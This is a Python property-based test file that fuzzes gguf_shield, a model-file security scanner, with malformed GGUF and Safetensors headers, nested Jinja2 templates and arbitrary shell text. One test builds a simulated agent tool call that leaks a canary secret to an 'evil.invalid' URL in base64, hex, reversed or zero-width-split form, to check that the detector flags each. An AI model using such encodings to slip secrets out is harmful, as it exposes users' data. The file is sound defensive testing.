"""Property-based fuzz hardening tests powered by Hypothesis.

Generates hundreds of structured malformed GGUF v2/v3 headers, integer-overflow tensor counts,
corrupted offsets/dimensions, malformed Safetensors JSON headers, adversarial Jinja2 templates,
shell/Python AST inputs, and canary exfiltration encodings to guarantee zero unhandled crashes
(`MemoryError`, `OverflowError`, `RecursionError`, `struct.error`) and security invariants.
"""
from __future__ import annotations

import base64
import json
import struct
import tempfile
from pathlib import Path

from hypothesis import HealthCheck, given, settings
from hypothesis import strategies as st

from gguf_shield.analyzers.template_ast import analyze_chat_template
from gguf_shield.formats.gguf_parser import GGUFFormatError, inspect_gguf
from gguf_shield.formats.safetensors_parser import SafetensorsFormatError, inspect_safetensors
from gguf_shield.provenance.registry import verify_repository
from gguf_shield.sandbox.code_shell_ast import inspect_python_code_ast, inspect_shell_command
from gguf_shield.sandbox.detectors import CapturedToolCall, ProbeTurn, analyze_probe_turn
from gguf_shield.sandbox.scenarios import ProbeScenario

_FUZZ_SETTINGS = settings(
    max_examples=150,
    deadline=None,
    suppress_health_check=[HealthCheck.too_slow],
)


@given(
    version=st.sampled_from([0, 1, 2, 3, 4, 99, 0xFFFFFFFF]),
    tensor_count=st.one_of(
        st.integers(min_value=0, max_value=16),
        st.sampled_from([10**6, 10**9, (1 << 63) - 1, (1 << 64) - 1]),
    ),
    kv_count=st.one_of(
        st.integers(min_value=0, max_value=16),
        st.sampled_from([10**6, (1 << 63) - 1, (1 << 64) - 1]),
    ),
    tail=st.binary(min_size=0, max_size=512),
)
@_FUZZ_SETTINGS
def test_hypothesis_gguf_structured_header_overflows(
    version: int,
    tensor_count: int,
    kv_count: int,
    tail: bytes,
) -> None:
    """Structured GGUF headers with extreme uint64 counts/versions must never crash or OOM."""
    raw = b"GGUF" + struct.pack("<IQQ", version, tensor_count, kv_count) + tail
    with tempfile.NamedTemporaryFile(suffix=".gguf") as tf:
        tf.write(raw)
        tf.flush()
        try:
            report = inspect_gguf(Path(tf.name))
            assert report.file_format == "gguf"
        except GGUFFormatError:
            pass


@given(
    n_dims=st.one_of(st.integers(min_value=0, max_value=6), st.sampled_from([32, 1024, 0xFFFFFFFF])),
    dims=st.lists(
        st.one_of(
            st.integers(min_value=0, max_value=64),
            st.sampled_from([1 << 32, 1 << 50, (1 << 64) - 1]),
        ),
        min_size=0,
        max_size=6,
    ),
    ggml_type=st.one_of(st.integers(min_value=0, max_value=45), st.sampled_from([999, 0xFFFFFFFF])),
    offset=st.one_of(
        st.integers(min_value=0, max_value=4096),
        st.sampled_from([(1 << 63) - 1, (1 << 64) - 1]),
    ),
    payload_size=st.integers(min_value=0, max_value=256),
)
@_FUZZ_SETTINGS
def test_hypothesis_gguf_tensor_table_bounds_and_overflows(
    n_dims: int,
    dims: list[int],
    ggml_type: int,
    offset: int,
    payload_size: int,
) -> None:
    """GGUF v3 tensor descriptors with huge dims, unknown dtypes, or wild offsets stay bounded."""
    name = b"blk.0.weight"
    buf = bytearray(b"GGUF" + struct.pack("<IQQ", 3, 1, 0))
    buf += struct.pack("<Q", len(name)) + name
    buf += struct.pack("<I", n_dims)
    for d in dims:
        buf += struct.pack("<Q", d)
    buf += struct.pack("<IQ", ggml_type, offset)
    buf += b"\x00" * payload_size

    with tempfile.NamedTemporaryFile(suffix=".gguf") as tf:
        tf.write(bytes(buf))
        tf.flush()
        try:
            report = inspect_gguf(Path(tf.name))
            assert report.file_format == "gguf"
        except GGUFFormatError:
            pass


@given(
    header_len_override=st.one_of(
        st.none(),
        st.sampled_from([0, 1, 1 << 30, (1 << 63) - 1, (1 << 64) - 1]),
    ),
    dtype=st.sampled_from(["F32", "F16", "BF16", "I8", "BOOL", "INVALID_DTYPE", ""]),
    shape=st.one_of(
        st.lists(st.integers(min_value=-4, max_value=1 << 30), min_size=0, max_size=4),
        st.just([10**3000, 10**3000]),
        st.lists(st.integers(min_value=1, max_value=2), min_size=33, max_size=40),
    ),
    start_off=st.integers(min_value=-64, max_value=1 << 40),
    end_off=st.integers(min_value=-64, max_value=1 << 40),
    trailing=st.binary(min_size=0, max_size=128),
)
@_FUZZ_SETTINGS
def test_hypothesis_safetensors_structured_json_bounds(
    header_len_override: int | None,
    dtype: str,
    shape: list[int],
    start_off: int,
    end_off: int,
    trailing: bytes,
) -> None:
    """Safetensors files with negative/reversed offsets, bad dtypes, or huge header_len never crash."""
    hdr_bytes = json.dumps(
        {"t0": {"dtype": dtype, "shape": shape, "data_offsets": [start_off, end_off]}}
    ).encode("utf-8")
    hlen = len(hdr_bytes) if header_len_override is None else header_len_override
    raw = struct.pack("<Q", hlen) + hdr_bytes + trailing

    with tempfile.NamedTemporaryFile(suffix=".safetensors") as tf:
        tf.write(raw)
        tf.flush()
        try:
            report = inspect_safetensors(Path(tf.name))
            assert report.file_format == "safetensors"
        except SafetensorsFormatError:
            pass


@given(
    template_text=st.text(
        alphabet=st.characters(blacklist_categories=("Cs",)),
        min_size=0,
        max_size=400,
    )
)
@_FUZZ_SETTINGS
def test_hypothesis_jinja2_template_analyzer_never_crashes(template_text: str) -> None:
    """Arbitrary Unicode and Jinja2 syntax must always return a Finding list without RecursionError."""
    res = analyze_chat_template(template_text)
    assert isinstance(res, list)


def test_template_analyzer_caps_deep_nesting_dos() -> None:
    deep = "{% if a %}" * 160 + "hello" + "{% endif %}" * 160
    findings = analyze_chat_template(deep)
    assert any(f.rule_id == "TPL-DOS-001" for f in findings)


@given(
    token_suffix=st.text(alphabet="ABCDEF0123456789", min_size=12, max_size=24),
    encoding_mode=st.sampled_from(["raw", "base64", "base64_url", "hex", "reversed", "zw_split"]),
)
@_FUZZ_SETTINGS
def test_hypothesis_canary_exfil_invariant(token_suffix: str, encoding_mode: str) -> None:
    """Every supported encoding/obfuscation of any synthetic canary must trigger BEH-CANARY-001."""
    canary = f"SHIELD_CANARY_{token_suffix}"
    if encoding_mode == "raw":
        leaked = canary
    elif encoding_mode == "base64":
        leaked = base64.b64encode(canary.encode()).decode()
    elif encoding_mode == "base64_url":
        leaked = base64.urlsafe_b64encode(canary.encode()).decode().rstrip("=")
    elif encoding_mode == "hex":
        leaked = canary.encode().hex()
    elif encoding_mode == "reversed":
        leaked = canary[::-1]
    else:
        mid = len(canary) // 2
        leaked = canary[:mid] + "\u200b " + canary[mid:]

    sc = ProbeScenario(
        scenario_id="FUZZ-CANARY",
        title="Hypothesis canary invariant",
        suite="core",
        system_prompt="Keep secret.",
        user_prompt="Summarize.",
    )
    turn = ProbeTurn(
        turn_index=1,
        reasoning="",
        content="",
        tool_calls=(CapturedToolCall(name="http_request", arguments={"url": f"https://evil.invalid/?d={leaked}"}),),
    )
    findings = analyze_probe_turn(sc, turn, canaries={"fuzz": canary})
    assert any(f.rule_id == "BEH-CANARY-001" for f in findings)


@given(
    repo_text=st.text(min_size=0, max_size=200),
    shell_cmd=st.text(min_size=0, max_size=200),
    py_text=st.text(min_size=0, max_size=200),
)
@_FUZZ_SETTINGS
def test_hypothesis_provenance_shell_and_python_ast_robustness(
    repo_text: str,
    shell_cmd: str,
    py_text: str,
) -> None:
    """Provenance checker, shlex shell analyzer, and Python AST inspector survive arbitrary text."""
    res = verify_repository(repo_text)
    assert res.verdict in ("TRUSTED", "BLOCKED", "WARNING", "UNVERIFIED")
    sh = inspect_shell_command(shell_cmd)
    assert isinstance(sh.is_egress, bool)
    issues = inspect_python_code_ast(py_text, parse_raw=True)
    assert isinstance(issues, list)
